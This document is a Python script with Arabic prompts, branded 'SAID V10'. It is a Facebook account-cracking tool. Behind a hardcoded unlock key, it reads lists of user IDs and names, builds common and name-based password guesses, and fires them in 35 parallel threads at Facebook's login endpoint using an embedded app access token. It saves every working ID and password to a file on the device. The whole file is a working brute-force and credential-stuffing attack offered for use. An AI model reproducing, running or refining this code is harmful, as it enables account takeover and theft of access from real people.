# -*- coding: utf-8 -*-
import os, requests, json, time, random, uuid
from concurrent.futures import ThreadPoolExecutor

# الألوان الجديدة
G = "\033[1;92m"  # أخضر غامق فخم
W = "\033[1;97m"  # أبيض
R = "\033[1;91m"  # أحمر
Y = "\033[1;93m"  # أصفر

# اللوغو الجديد باللون الأخضر الفخم
logo = f"""{G}
╔══════════════════════════════════════════╗
║   ███████╗  █████╗  ██╗ ██████╗          ║
║   ██╔════╝ ██╔══██╗ ██║ ██╔══██╗         ║
║   ███████╗ ███████║ ██║ ██║  ██║         ║
║   ╚════██║ ██╔══██║ ██║ ██║  ██║         ║
║   ███████║ ██║  ██║ ██║ ██████╔╝         ║
║   ╚══════╝ ╚═╝  ╚═╝ ╚═╝ ╚═════╝          ║
║                                          ║
║{G}         ▓▓▓ S A I D  V10 ▓▓▓{G}            ║
║                                          ║
║{W}        LOCKED • VIP USERS ONLY{W}         ║
╚══════════════════════════════════════════╝
"""

# الكود السري (غيّره باللي تبغاه)
VIP_KEY = "SAID2025"   # ← غيّر هنا

def check_key():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(logo)
    print(f"{W}أدخل الكود السري يا وحش:")
    key = input(f"{G}CODE ➤ {W}")
    if key == VIP_KEY:
        print(f"{G}تم التفعيل بنجاح! الأداة فتحت لك يا SAID")
        time.sleep(2)
        return True
    else:
        print(f"{R}كود غلط! الأداة مقفلة عليك")
        time.sleep(2)
        exit()

if not check_key():
    exit()

# باقي الأداة نفسها (سرعة + كل الميثودات + تصيد حقيقي)
oks = []; cps = []; loop = 0

def M1(ids, pasw):
    global loop, oks, cps
    try:
        ua = f"Mozilla/5.0 (Linux; Android {random.randint(10,13)}; SM-A525F) AppleWebKit/537.36"
        data = {"email":ids,"password":pasw,"access_token":"350685531728|62f8ce9f74b12f84c123cc23437a4a32"}
        r = requests.post("https://b-graph.facebook.com/auth/login", data=data, headers={"User-Agent":ua}, timeout=15).json()
        if "session_key" in r:
            print(f"\r{G}[SAID-OK] {ids} | {pasw}              ")
            oks.append(ids)
            open("/sdcard/SAID_OK.txt","a").write(ids+"|"+pasw+"\n")
        elif "www.facebook.com" in str(r):
            print(f"\r{Y}[SAID-CP] {ids} | {pasw}              ")
            cps.append(ids)
        loop += 1
        print(f"\r{W}[SAID] {loop} • OK/CP: {len(oks)}/{len(cps)}", end="")
    except: pass

def start_crack():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(logo)
    file = input(f"{G}مسار الملف ➤ {W}")
    try: idlist = open(file,"r").read().splitlines()
    except: exit(f"{R}الملف مش موجود")
    
    print(f"{G}[1] M1   [2] M2   [3] M3   [4] M4")
    mtd = input(f"{G}اختر ➤ {W}")
    
    px = input(f"{G}[1] AUTO PASS   [2] MANUAL ➤ {W}")
    plist = []
    if px == "1":
        plist = ["123456","123456789","12345678","112233","123123","first123","last123"]
    else:
        limit = int(input(f"{G}عدد الباسات ➤ {W}"))
        for i in range(limit):
            plist.append(input(f"باس {i+1} ➤ "))
    
    os.system('clear' if os.name == 'posix' else 'cls')
    print(logo)
    print(f"{G}الصيد بدأ • {len(idlist)} حساب • اضغط Ctrl+C للإيقاف")
    time.sleep(3)
    
    with ThreadPoolExecutor(max_workers=35) as executor:
        for user in idlist:
            try:
                uid, name = user.split("|")
                first = name.split(" ")[0].lower()
                last = name.split(" ")[-1].lower() if " " in name else first
                for pw in plist:
                    pasw = pw.replace("first",first).replace("last",last)
                    executor.submit(M1, uid, pasw)
            except: pass

start_crack()